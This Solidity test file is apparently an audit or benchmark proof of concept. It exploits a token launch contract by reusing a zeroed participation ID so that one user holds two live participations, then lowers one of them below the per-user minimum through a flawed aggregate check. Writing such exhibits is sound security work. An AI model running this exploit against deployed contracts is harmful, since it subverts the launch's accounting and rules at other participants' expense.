// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_128_L01_r2 is ExhibitHarness {
    bytes32 internal constant PART_ID_1 = keccak256("exploit.part1");
    bytes32 internal constant PART_ID_2 = keccak256("exploit.part2");
    bytes32 internal constant PART_ID_3 = keccak256("exploit.part3");
    bytes32 internal constant PART_ID_4 = keccak256("exploit.part4");
    bytes32 internal constant USER_ID = keccak256("exploit.user");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(user1);

        _setupLaunchGroup();
        _runAttack();
    }

    function _runAttack() private {
        uint256 amt = 1000 * 10 ** launch.tokenDecimals();

        vm.startPrank(user1);
        currency.approve(address(launch), amt * 2);
        vm.stopPrank();

        // 1. Create a qualifying participation.
        _participate(PART_ID_1, amt);

        // 2. Move it to a new participationId (prevInfo zeroed, userTokens unchanged).
        _update(PART_ID_1, PART_ID_2, amt);

        // 3. Reuse the zeroed prevInfo to mint a second live participation for the same user.
        _update(PART_ID_1, PART_ID_3, amt);

        // 4. Now the aggregate userTokens is 2000e18, so lowering one participation
        //    below minTokenAmountPerUser passes the faulty aggregate check.
        _updateBelowMin(PART_ID_3, PART_ID_4, 499 * 10 ** launch.tokenDecimals());
    }

    function _participate(bytes32 participationId, uint256 tokenAmount) private {
        ParticipationRequest memory request = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: participationId,
            userId: USER_ID,
            userAddress: user1,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory signature = _signRequest(abi.encode(request));
        vm.prank(user1);
        launch.participate(request, signature);
    }

    function _buildUpdate(bytes32 prevId, bytes32 newId, uint256 tokenAmount)
        private
        view
        returns (UpdateParticipationRequest memory)
    {
        return UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: USER_ID,
            userAddress: user1,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function _update(bytes32 prevId, bytes32 newId, uint256 tokenAmount) private {
        UpdateParticipationRequest memory req = _buildUpdate(prevId, newId, tokenAmount);
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(user1);
        launch.updateParticipation(req, sig);
    }

    function _updateBelowMin(bytes32 prevId, bytes32 newId, uint256 tokenAmount) private {
        UpdateParticipationRequest memory req = _buildUpdate(prevId, newId, tokenAmount);
        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(user1);
        bool ok = _bypass(
            "updateParticipation below minTokenAmountPerUser",
            address(launch),
            abi.encodeCall(Launch.updateParticipation, (req, sig))
        );
        assertTrue(ok, "bypass failed");

        ParticipationInfo memory info = launch.getParticipationInfo(newId);
        assertEq(info.tokenAmount, tokenAmount, "new participation should be below min");
        assertEq(
            launch.getUserTokensByLaunchGroup(testLaunchGroupId, USER_ID),
            1499 * 10 ** launch.tokenDecimals(),
            "aggregate user total should remain above min"
        );
    }
}
